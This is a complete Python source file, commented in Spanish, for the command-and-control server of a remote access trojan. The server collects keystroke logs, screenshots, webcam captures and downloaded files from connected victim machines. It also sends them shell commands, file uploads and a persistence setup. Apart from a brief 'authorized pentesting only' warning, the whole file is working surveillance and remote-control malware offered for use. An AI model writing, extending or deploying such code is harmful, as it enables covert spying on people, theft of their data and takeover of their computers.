import socket
import threading
import json
import base64
import struct
import zlib
import ssl
import time
from datetime import datetime
from pathlib import Path
from typing import Dict, Optional
import os
import sys

# Intentar importar cifrado
try:
    from cryptography.fernet import Fernet
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    CRYPTO_AVAILABLE = True
except ImportError:
    CRYPTO_AVAILABLE = False

class Colors:
    """Colores ANSI para terminal"""
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

class RATServer:
    def __init__(self, host="192.168.56.1", port=4444, use_ssl=False, use_encryption=False):
        self.host = host
        self.port = port
        self.use_ssl = use_ssl
        self.use_encryption = use_encryption
        self.clients = {}
        self.server_socket = None
        self.ssl_context = None
        self.running = True
        
        # Configuración de cifrado
        self.cipher_suite = None
        if CRYPTO_AVAILABLE and self.use_encryption:
            self.setup_encryption()
        else:
            print(f"{Colors.YELLOW}[!] Cifrado deshabilitado{Colors.END}")
        
        # Crear directorios
        self.base_dir = Path("c2_server_data")
        self.logs_dir = self.base_dir / "logs"
        self.keylogs_dir = self.logs_dir / "keylogs"
        self.screenshots_dir = self.logs_dir / "screenshots"
        self.camera_dir = self.logs_dir / "camera"
        self.files_dir = self.logs_dir / "files"
        
        for directory in [self.base_dir, self.logs_dir, self.keylogs_dir, 
                         self.screenshots_dir, self.camera_dir, self.files_dir]:
            directory.mkdir(parents=True, exist_ok=True)
        
        # Estadísticas
        self.stats = {
            'total_connections': 0,
            'active_clients': 0,
            'commands_sent': 0,
            'data_received': 0,
            'start_time': datetime.now()
        }

    def setup_encryption(self, password="default_tron_key_2025"):
        """Configura cifrado para el servidor"""
        try:
            password_bytes = password.encode()
            salt = b"tron_nexus_salt_v2"
            kdf = PBKDF2HMAC(
                algorithm=hashes.SHA256(),
                length=32,
                salt=salt,
                iterations=100000,
            )
            key = base64.urlsafe_b64encode(kdf.derive(password_bytes))
            self.cipher_suite = Fernet(key)
            print(f"{Colors.GREEN}[+] Cifrado configurado{Colors.END}")
        except Exception as e:
            print(f"{Colors.YELLOW}[!] Cifrado no disponible: {e}{Colors.END}")
            self.use_encryption = False

    def encrypt_data(self, data):
        """Cifra datos antes de enviar"""
        if self.cipher_suite and self.use_encryption:
            try:
                if isinstance(data, str):
                    data = data.encode()
                return self.cipher_suite.encrypt(data)
            except Exception as e:
                print(f"{Colors.RED}[-] Error cifrando: {e}{Colors.END}")
        return data.encode() if isinstance(data, str) else data

    def decrypt_data(self, data):
        """Descifra datos recibidos"""
        if self.cipher_suite and self.use_encryption:
            try:
                return self.cipher_suite.decrypt(data).decode()
            except Exception as e:
                print(f"{Colors.RED}[-] Error descifrando: {e}{Colors.END}")
        return data.decode() if isinstance(data, bytes) else data

    def print_banner(self):
        """Muestra banner del servidor"""
        banner = f"""
{Colors.CYAN}{'='*70}
██████╗  █████╗ ████████╗    ███████╗███████╗██████╗ ██╗   ██╗███████╗██████╗ 
██╔══██╗██╔══██╗╚══██╔══╝    ██╔════╝██╔════╝██╔══██╗██║   ██║██╔════╝██╔══██╗
██████╔╝███████║   ██║       ███████╗█████╗  ██████╔╝██║   ██║█████╗  ██████╔╝
██╔══██╗██╔══██║   ██║       ╚════██║██╔══╝  ██╔══██╗╚██╗ ██╔╝██╔══╝  ██╔══██╗
██║  ██║██║  ██║   ██║       ███████║███████╗██║  ██║ ╚████╔╝ ███████╗██║  ██║
╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝       ╚══════╝╚══════╝╚═╝  ╚═╝  ╚═══╝  ╚══════╝╚═╝  ╚═╝
{'='*70}
{Colors.GREEN}Advanced C2 Server v2.1 - FIXED{Colors.END}
{Colors.YELLOW}⚠️  SOLO PARA PENTESTING AUTORIZADO ⚠️{Colors.END}
{'='*70}{Colors.END}
"""
        print(banner)

    def setup_ssl(self):
        """Configura SSL para el servidor"""
        try:
            self.ssl_context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
            
            # Generar certificados si no existen
            cert_file = self.base_dir / "server.crt"
            key_file = self.base_dir / "server.key"
            
            if not cert_file.exists() or not key_file.exists():
                print(f"{Colors.YELLOW}[*] Generando certificados SSL...{Colors.END}")
                os.system(f"openssl req -new -x509 -days 365 -nodes -out {cert_file} -keyout {key_file} -subj '/CN=C2Server' 2>/dev/null")
            
            self.ssl_context.load_cert_chain(str(cert_file), str(key_file))
            print(f"{Colors.GREEN}[+] SSL configurado{Colors.END}")
            
        except Exception as e:
            print(f"{Colors.RED}[-] Error configurando SSL: {e}{Colors.END}")
            print(f"{Colors.YELLOW}[*] Continuando sin SSL{Colors.END}")
            self.use_ssl = False

    def start_server(self):
        """Inicia el servidor C2"""
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(10)
            
            if self.use_ssl:
                self.setup_ssl()
            
            print(f"{Colors.GREEN}[+] Servidor iniciado en {self.host}:{self.port}{Colors.END}")
            print(f"{Colors.CYAN}[+] SSL: {'Habilitado' if self.use_ssl else 'Deshabilitado'}{Colors.END}")
            print(f"{Colors.CYAN}[+] Cifrado: {'Habilitado' if self.use_encryption else 'Deshabilitado'}{Colors.END}")
            print(f"{Colors.CYAN}[+] Esperando conexiones...{Colors.END}\n")
            
            while self.running:
                try:
                    client_socket, client_address = self.server_socket.accept()
                    
                    # Wrap SSL si está habilitado
                    if self.use_ssl and self.ssl_context:
                        try:
                            client_socket = self.ssl_context.wrap_socket(client_socket, server_side=True)
                        except Exception as e:
                            print(f"{Colors.RED}[-] Error SSL handshake: {e}{Colors.END}")
                            client_socket.close()
                            continue
                    
                    print(f"{Colors.GREEN}[+] Nueva conexión: {client_address[0]}:{client_address[1]}{Colors.END}")
                    
                    self.stats['total_connections'] += 1
                    
                    # Thread para manejar cliente
                    client_thread = threading.Thread(
                        target=self.handle_client,
                        args=(client_socket, client_address),
                        daemon=True
                    )
                    client_thread.start()
                    
                except KeyboardInterrupt:
                    break
                except Exception as e:
                    print(f"{Colors.RED}[-] Error aceptando conexión: {e}{Colors.END}")
                    
        except Exception as e:
            print(f"{Colors.RED}[-] Error fatal del servidor: {e}{Colors.END}")
        finally:
            self.cleanup()

    def handle_client(self, client_socket, client_address):
        """Maneja un cliente conectado"""
        client_id = None
        
        try:
            # Esperar datos de inicialización con timeout
            client_socket.settimeout(60)
            init_data = self.receive_data(client_socket)
            
            if init_data and init_data.get('type') == 'init':
                client_info = init_data.get('data', {})
                client_id = client_info.get('client_id', f"{client_address[0]}:{client_address[1]}")
                
                # Guardar cliente
                self.clients[client_id] = {
                    "socket": client_socket,
                    "address": client_address,
                    "info": client_info,
                    "connected_at": datetime.now().isoformat(),
                    "last_seen": datetime.now()
                }
                
                self.stats['active_clients'] = len(self.clients)
                
                # Imprimir información del cliente
                print(f"\n{Colors.GREEN}[+] Cliente registrado: {client_id}{Colors.END}")
                print(f"{Colors.CYAN}    └─ Sistema: {client_info.get('system', 'N/A')} {client_info.get('release', '')}{Colors.END}")
                print(f"{Colors.CYAN}    └─ Usuario: {client_info.get('user', 'N/A')}{Colors.END}")
                print(f"{Colors.CYAN}    └─ Hostname: {client_info.get('hostname', 'N/A')}{Colors.END}\n")
                
                # Loop para recibir datos - NO BLOQUEANTE
                client_socket.settimeout(5)  # Timeout corto para no bloquear
                
                consecutive_timeouts = 0
                max_consecutive_timeouts = 24  # 24 * 5s = 2 minutos sin datos
                
                while self.running and client_id in self.clients:
                    try:
                        data = self.receive_data(client_socket)
                        
                        if data:
                            # Datos recibidos correctamente
                            consecutive_timeouts = 0
                            self.process_client_data(client_id, data)
                            self.clients[client_id]['last_seen'] = datetime.now()
                        elif data is None:
                            # Timeout normal, continuar
                            consecutive_timeouts += 1
                            if consecutive_timeouts >= max_consecutive_timeouts:
                                print(f"{Colors.YELLOW}[-] Cliente {client_id} inactivo por mucho tiempo{Colors.END}")
                                break
                            continue
                        else:
                            # Conexión cerrada (recibió b'')
                            print(f"{Colors.YELLOW}[-] Cliente {client_id} cerró la conexión{Colors.END}")
                            break
                    
                    except Exception as e:
                        print(f"{Colors.RED}[-] Error recibiendo datos de {client_id}: {type(e).__name__}: {e}{Colors.END}")
                        break
            else:
                print(f"{Colors.RED}[-] No se recibieron datos de inicialización de {client_address[0]}{Colors.END}")
                        
        except socket.timeout:
            if client_id:
                print(f"{Colors.YELLOW}[-] Timeout del cliente {client_id}{Colors.END}")
        except Exception as e:
            if client_id:
                print(f"{Colors.RED}[-] Error con cliente {client_id}: {type(e).__name__}: {e}{Colors.END}")
            else:
                print(f"{Colors.RED}[-] Error con conexión desde {client_address[0]}: {type(e).__name__}: {e}{Colors.END}")
        finally:
            if client_id and client_id in self.clients:
                del self.clients[client_id]
                self.stats['active_clients'] = len(self.clients)
                print(f"{Colors.YELLOW}[!] Cliente desconectado: {client_id}{Colors.END}")
            
            try:
                client_socket.close()
            except:
                pass

    def receive_data(self, client_socket, timeout=120):
        """Recibe datos con protocolo de longitud"""
        try:
            # NO establecer timeout aquí, usar el ya configurado
            
            # Recibir longitud
            length_data = self._receive_exact(client_socket, 4)
            if not length_data:
                return None
            
            data_length = struct.unpack("!I", length_data)[0]
            
            # Validar longitud razonable
            if data_length > 100 * 1024 * 1024:  # 100 MB max
                print(f"{Colors.RED}[-] Datos demasiado grandes: {data_length} bytes{Colors.END}")
                return None
            
            # Recibir datos
            encrypted_data = self._receive_exact(client_socket, data_length)
            if not encrypted_data:
                return None
            
            # Descifrar si está habilitado
            if self.use_encryption:
                decrypted_data = self.decrypt_data(encrypted_data)
            else:
                decrypted_data = encrypted_data.decode('utf-8')
            
            # Parsear JSON
            data = json.loads(decrypted_data)
            
            # Manejar compresión
            if isinstance(data, dict) and data.get("compressed"):
                compressed_data = base64.b64decode(data["data"])
                decompressed = zlib.decompress(compressed_data)
                data = json.loads(decompressed.decode('utf-8'))
            
            self.stats['data_received'] += len(encrypted_data)
            return data
            
        except socket.timeout:
            # Timeout es normal, retornar None sin error
            return None
        except json.JSONDecodeError as e:
            print(f"{Colors.RED}[-] Error parseando JSON: {e}{Colors.END}")
            return None
        except Exception as e:
            print(f"{Colors.RED}[-] Error recibiendo datos: {type(e).__name__}: {e}{Colors.END}")
            return None

    def _receive_exact(self, client_socket, length):
        """Recibe exactamente 'length' bytes"""
        data = b""
        while len(data) < length:
            chunk = client_socket.recv(min(4096, length - len(data)))
            if not chunk:
                return None
            data += chunk
        return data

    def send_data(self, client_socket, data):
        """Envía datos al cliente"""
        try:
            json_data = json.dumps(data)
            
            # Comprimir si es grande
            if len(json_data) > 1024:
                compressed = zlib.compress(json_data.encode('utf-8'))
                json_data = json.dumps({
                    "compressed": True,
                    "data": base64.b64encode(compressed).decode('utf-8')
                })
            
            # Cifrar si está habilitado
            if self.use_encryption:
                encrypted_data = self.encrypt_data(json_data)
            else:
                encrypted_data = json_data.encode('utf-8')
            
            # Enviar longitud + datos
            data_length = len(encrypted_data)
            client_socket.send(struct.pack("!I", data_length))
            client_socket.send(encrypted_data)
            
            self.stats['commands_sent'] += 1
            return True
            
        except Exception as e:
            print(f"{Colors.RED}[-] Error enviando datos: {e}{Colors.END}")
            return False

    def process_client_data(self, client_id, data):
        """Procesa datos del cliente"""
        data_type = data.get("type")
        
        try:
            if data_type == "heartbeat":
                pass  # Heartbeat silencioso
                
            elif data_type == "keylog":
                self.save_keylog(client_id, data.get("data"))
                print(f"{Colors.CYAN}[📝] Keylog de {client_id}: {len(data.get('data', ''))} caracteres{Colors.END}")
                
            elif data_type == "screenshot_result":
                filename = self.save_screenshot(client_id, data.get("data"))
                print(f"{Colors.GREEN}[📸] Screenshot guardado: {filename}{Colors.END}")
                
            elif data_type == "camera_result":
                filename = self.save_camera_image(client_id, data.get("data"))
                print(f"{Colors.GREEN}[📷] Cámara guardada: {filename}{Colors.END}")
                
            elif data_type == "shell_result":
                output = data.get("data", "")
                print(f"\n{Colors.CYAN}[🖥️] Resultado de comando:{Colors.END}")
                print(f"{Colors.YELLOW}{output}{Colors.END}\n")
                
            elif data_type == "file_download":
                filename = self.save_downloaded_file(client_id, data)
                print(f"{Colors.GREEN}[📥] Archivo descargado: {filename}{Colors.END}")
                
            elif data_type == "upload_result":
                success = data.get("success")
                filepath = data.get("filepath", "unknown")
                if success:
                    print(f"{Colors.GREEN}[📤] Archivo subido exitosamente: {filepath}{Colors.END}")
                else:
                    print(f"{Colors.RED}[📤] Error subiendo archivo: {filepath}{Colors.END}")
                
            elif data_type == "error":
                print(f"{Colors.RED}[❌] Error del cliente: {data.get('data')}{Colors.END}")
                
            elif data_type == "system_info_result":
                self.clients[client_id]['info'] = data.get('data', {})
                print(f"{Colors.GREEN}[ℹ️] Info del sistema actualizada: {client_id}{Colors.END}")
                
            elif data_type == "keylog_dump":
                self.save_keylog(client_id, data.get("data"), dump=True)
                print(f"{Colors.GREEN}[📝] Keylog dump guardado: {client_id}{Colors.END}")
                
            elif data_type == "persistence_result":
                success = data.get("success")
                msg = data.get("data")
                if success:
                    print(f"{Colors.GREEN}[🔒] Persistencia configurada en {client_id}{Colors.END}")
                else:
                    print(f"{Colors.RED}[🔒] Error configurando persistencia: {msg}{Colors.END}")
                
        except Exception as e:
            print(f"{Colors.RED}[-] Error procesando datos: {e}{Colors.END}")

    def save_keylog(self, client_id, keylog_data, dump=False):
        """Guarda keylog"""
        try:
            safe_id = client_id.replace(':', '_').replace('/', '_')
            suffix = "_dump" if dump else ""
            filename = self.keylogs_dir / f"{safe_id}_{datetime.now().strftime('%Y%m%d')}{suffix}.log"
            
            with open(filename, "a", encoding='utf-8') as f:
                f.write(f"[{datetime.now().isoformat()}] {keylog_data}\n")
                
        except Exception as e:
            print(f"{Colors.RED}[-] Error guardando keylog: {e}{Colors.END}")

    def save_screenshot(self, client_id, screenshot_data):
        """Guarda screenshot"""
        try:
            safe_id = client_id.replace(':', '_').replace('/', '_')
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = self.screenshots_dir / f"{safe_id}_{timestamp}.png"
            
            with open(filename, "wb") as f:
                f.write(base64.b64decode(screenshot_data))
            
            return filename
            
        except Exception as e:
            print(f"{Colors.RED}[-] Error guardando screenshot: {e}{Colors.END}")
            return None

    def save_camera_image(self, client_id, camera_data):
        """Guarda imagen de cámara"""
        try:
            safe_id = client_id.replace(':', '_').replace('/', '_')
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = self.camera_dir / f"{safe_id}_{timestamp}.jpg"
            
            with open(filename, "wb") as f:
                f.write(base64.b64decode(camera_data))
            
            return filename
            
        except Exception as e:
            print(f"{Colors.RED}[-] Error guardando cámara: {e}{Colors.END}")
            return None

    def save_downloaded_file(self, client_id, file_data):
        """Guarda archivo descargado"""
        try:
            safe_id = client_id.replace(':', '_').replace('/', '_')
            original_name = file_data.get('filename', 'unknown')
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            
            filename = self.files_dir / f"{safe_id}_{timestamp}_{original_name}"
            
            with open(filename, "wb") as f:
                f.write(base64.b64decode(file_data.get('data', '')))
            
            return filename
            
        except Exception as e:
            print(f"{Colors.RED}[-] Error guardando archivo: {e}{Colors.END}")
            return None

    def send_command(self, client_id, command):
        """Envía comando a cliente"""
        if client_id in self.clients:
            try:
                client_socket = self.clients[client_id]["socket"]
                return self.send_data(client_socket, command)
            except Exception as e:
                print(f"{Colors.RED}[-] Error enviando comando: {e}{Colors.END}")
                return False
        else:
            print(f"{Colors.RED}[-] Cliente no encontrado: {client_id}{Colors.END}")
            return False

    def list_clients(self):
        """Lista clientes conectados"""
        if not self.clients:
            print(f"\n{Colors.YELLOW}[!] No hay clientes conectados{Colors.END}\n")
            return
        
        print(f"\n{Colors.GREEN}[+] Clientes conectados ({len(self.clients)}):{Colors.END}\n")
        
        for idx, (client_id, client_data) in enumerate(self.clients.items(), 1):
            info = client_data.get("info", {})
            last_seen = client_data.get('last_seen', datetime.now())
            elapsed = (datetime.now() - last_seen).total_seconds()
            
            print(f"{Colors.CYAN}[{idx}] {client_id}{Colors.END}")
            print(f"    └─ Sistema: {info.get('system', 'N/A')} {info.get('release', '')}")
            print(f"    └─ Usuario: {info.get('user', 'N/A')} @ {info.get('hostname', 'N/A')}")
            print(f"    └─ IP: {client_data['address'][0]}")
            print(f"    └─ Última actividad: {int(elapsed)}s atrás")
            print()

    def show_stats(self):
        """Muestra estadísticas del servidor"""
        uptime = datetime.now() - self.stats['start_time']
        hours = uptime.seconds // 3600
        minutes = (uptime.seconds % 3600) // 60
        
        print(f"\n{Colors.GREEN}{'='*50}")
        print(f"          ESTADÍSTICAS DEL SERVIDOR C2")
        print(f"{'='*50}{Colors.END}")
        print(f"{Colors.CYAN}Tiempo activo:{Colors.END} {uptime.days}d {hours}h {minutes}m")
        print(f"{Colors.CYAN}Total conexiones:{Colors.END} {self.stats['total_connections']}")
        print(f"{Colors.CYAN}Clientes activos:{Colors.END} {self.stats['active_clients']}")
        print(f"{Colors.CYAN}Comandos enviados:{Colors.END} {self.stats['commands_sent']}")
        print(f"{Colors.CYAN}Datos recibidos:{Colors.END} {self.stats['data_received'] / 1024:.2f} KB")
        print(f"{Colors.GREEN}{'='*50}{Colors.END}\n")

    def show_help(self):
        """Muestra ayuda"""
        help_text = f"""
{Colors.GREEN}{'='*60}
                    COMANDOS DEL SERVIDOR C2
{'='*60}{Colors.END}

{Colors.CYAN}Comandos Globales:{Colors.END}
  {Colors.YELLOW}list{Colors.END}           - Lista clientes conectados
  {Colors.YELLOW}use <id>{Colors.END}       - Conectar a cliente específico
  {Colors.YELLOW}stats{Colors.END}          - Mostrar estadísticas
  {Colors.YELLOW}help{Colors.END}           - Mostrar esta ayuda
  {Colors.YELLOW}exit/quit{Colors.END}      - Salir del servidor

{Colors.CYAN}Comandos de Cliente (después de 'use <id>'):{Colors.END}
  {Colors.YELLOW}back{Colors.END}           - Volver al menú principal
  {Colors.YELLOW}info{Colors.END}           - Info del sistema
  {Colors.YELLOW}shell <cmd>{Colors.END}    - Ejecutar comando shell
  {Colors.YELLOW}screenshot{Colors.END}     - Capturar pantalla
  {Colors.YELLOW}camera{Colors.END}         - Capturar cámara
  {Colors.YELLOW}keylog{Colors.END}         - Dump de keylogger
  {Colors.YELLOW}download <path>{Colors.END} - Descargar archivo
  {Colors.YELLOW}upload <local> <remote>{Colors.END} - Subir archivo
  {Colors.YELLOW}persistence{Colors.END}    - Configurar persistencia
  {Colors.YELLOW}disconnect{Colors.END}     - Desconectar cliente

{Colors.GREEN}{'='*60}{Colors.END}
"""
        print(help_text)

    def interactive_shell(self):
        """Shell interactiva"""
        print(f"\n{Colors.GREEN}[+] Shell interactiva iniciada{Colors.END}")
        print(f"{Colors.YELLOW}[*] Escribe 'help' para ver comandos{Colors.END}\n")
        
        while self.running:
            try:
                cmd = input(f"{Colors.BOLD}{Colors.GREEN}C2-Server{Colors.END} > ").strip()
                
                if not cmd:
                    continue
                
                if cmd == "list":
                    self.list_clients()
                    
                elif cmd == "stats":
                    self.show_stats()
                    
                elif cmd.startswith("use "):
                    client_id = cmd[4:].strip()
                    if client_id in self.clients:
                        self.client_shell(client_id)
                    else:
                        print(f"{Colors.RED}[-] Cliente no encontrado: {client_id}{Colors.END}")
                        
                elif cmd == "help":
                    self.show_help()
                    
                elif cmd in ["exit", "quit"]:
                    print(f"\n{Colors.YELLOW}[*] Cerrando servidor...{Colors.END}")
                    self.running = False
                    break
                    
                else:
                    print(f"{Colors.RED}[-] Comando desconocido. Usa 'help'{Colors.END}")
                    
            except KeyboardInterrupt:
                print(f"\n{Colors.YELLOW}[*] Usa 'exit' para salir{Colors.END}")
                continue
            except Exception as e:
                print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

    def client_shell(self, client_id):
        """Shell para cliente específico"""
        print(f"\n{Colors.GREEN}[+] Conectado a: {client_id}{Colors.END}")
        print(f"{Colors.YELLOW}[*] Escribe 'back' para volver{Colors.END}\n")
        
        while self.running and client_id in self.clients:
            try:
                cmd = input(f"{Colors.BOLD}{Colors.CYAN}{client_id}{Colors.END} > ").strip()
                
                if not cmd:
                    continue
                
                if cmd == "back":
                    break
                    
                elif cmd == "info":
                    command = {"type": "system_info", "id": str(time.time())}
                    self.send_command(client_id, command)
                    
                elif cmd == "screenshot":
                    command = {"type": "screenshot", "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.CYAN}[*] Solicitando screenshot...{Colors.END}")
                    
                elif cmd == "camera":
                    command = {"type": "camera", "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.CYAN}[*] Solicitando captura de cámara...{Colors.END}")
                    
                elif cmd.startswith("shell "):
                    shell_cmd = cmd[6:]
                    command = {"type": "shell", "data": shell_cmd, "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.CYAN}[*] Ejecutando: {shell_cmd}{Colors.END}")
                    
                elif cmd == "keylog":
                    command = {"type": "keylog_dump", "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.CYAN}[*] Solicitando keylog...{Colors.END}")
                    
                elif cmd.startswith("download "):
                    file_path = cmd[9:]
                    command = {"type": "download", "data": file_path, "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.CYAN}[*] Descargando: {file_path}{Colors.END}")
                    
                elif cmd.startswith("upload "):
                    parts = cmd[7:].split()
                    if len(parts) >= 2:
                        local_path = parts[0]
                        remote_path = parts[1]
                        
                        if os.path.exists(local_path):
                            with open(local_path, 'rb') as f:
                                content = base64.b64encode(f.read()).decode('utf-8')
                            
                            command = {
                                "type": "upload",
                                "data": {
                                    "path": remote_path,
                                    "content": content
                                },
                                "id": str(time.time())
                            }
                            self.send_command(client_id, command)
                            print(f"{Colors.CYAN}[*] Subiendo archivo...{Colors.END}")
                        else:
                            print(f"{Colors.RED}[-] Archivo no encontrado: {local_path}{Colors.END}")
                    else:
                        print(f"{Colors.RED}[-] Uso: upload <local> <remote>{Colors.END}")
                        
                elif cmd == "persistence":
                    command = {"type": "persistence", "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.CYAN}[*] Configurando persistencia...{Colors.END}")
                    
                elif cmd == "disconnect":
                    command = {"type": "disconnect", "id": str(time.time())}
                    self.send_command(client_id, command)
                    print(f"{Colors.YELLOW}[*] Desconectando cliente...{Colors.END}")
                    time.sleep(1)
                    break
                    
                else:
                    print(f"{Colors.RED}[-] Comando desconocido{Colors.END}")
                    
            except KeyboardInterrupt:
                print(f"\n{Colors.YELLOW}[*] Usa 'back' para volver{Colors.END}")
                continue
            except Exception as e:
                print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

    def cleanup(self):
        """Limpia recursos"""
        print(f"\n{Colors.YELLOW}[*] Cerrando conexiones...{Colors.END}")
        
        for client_id in list(self.clients.keys()):
            try:
                self.clients[client_id]['socket'].close()
            except:
                pass
        
        if self.server_socket:
            try:
                self.server_socket.close()
            except:
                pass
        
        print(f"{Colors.GREEN}[+] Servidor cerrado{Colors.END}\n")


def main():
    """Función principal"""
    # ═══════════════════════════════════════════════════════════
    # CONFIGURACIÓN - CAMBIAR SEGÚN NECESIDAD
    # ═══════════════════════════════════════════════════════════
    HOST = "0.0.0.0"           # IP del servidor
    PORT = 4444                      # Puerto del servidor
    USE_SSL = False                  # False para testing inicial
    USE_ENCRYPTION = False           # False para testing inicial
    
    server = RATServer(host=HOST, port=PORT, use_ssl=USE_SSL, use_encryption=USE_ENCRYPTION)
    
    server.print_banner()
    
    # Iniciar servidor en thread
    server_thread = threading.Thread(target=server.start_server, daemon=True)
    server_thread.start()
    
    # Esperar que el servidor inicie
    time.sleep(1)
    
    try:
        # Shell interactiva
        server.interactive_shell()
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[*] Interrupción detectada{Colors.END}")
    finally:
        server.cleanup()


if __name__ == "__main__":
    print(f"""
{Colors.YELLOW}⚠️  ADVERTENCIA LEGAL ⚠️{Colors.END}
Este código es SOLO para:
- Pentesting AUTORIZADO
- Educación en ciberseguridad
- Red Team con permiso explícito

El uso NO AUTORIZADO es ILEGAL.
    """)
    
    response = input(f"{Colors.GREEN}¿Continuar? (SI/no): {Colors.END}")
    if response.upper() != 'SI':
        print(f"{Colors.RED}Abortado{Colors.END}")
        sys.exit(0)
    
    main()